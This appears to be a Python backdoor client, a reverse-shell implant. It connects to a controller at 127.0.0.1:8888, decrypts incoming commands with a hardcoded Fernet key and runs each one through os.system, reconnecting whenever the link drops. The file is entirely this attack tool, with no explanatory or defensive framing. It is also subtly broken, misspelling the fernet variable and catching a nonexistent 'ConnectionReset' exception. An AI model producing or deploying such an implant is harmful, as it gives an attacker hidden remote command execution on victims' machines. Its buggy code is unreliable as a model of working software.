import socket
from cryptography.fernet import Fernet, InvalidToken
import os


def wait_for_available_connction(s: socket.socket, ip: str, port: int):
    while True:
        try:
            s.connect((ip, port))
            break
        except ConnectionRefusedError:
            continue


KEY = b'zfx6nDaITNGITVPuB0aVamkO7rWi-hdR4wO5FbbBM_Q='
IP = '127.0.0.1'
PORT = 8888
SOCKET = socket.socket()
fernet = Fernet(KEY)

wait_for_available_connction(SOCKET, IP, PORT)

while True:
    try:
        cmd = ferent.decrypt(SOCKET.recv(256)).decode()
        status = os.system(cmd)
    except ConnectionReset:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)
    except InvalidToken:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)

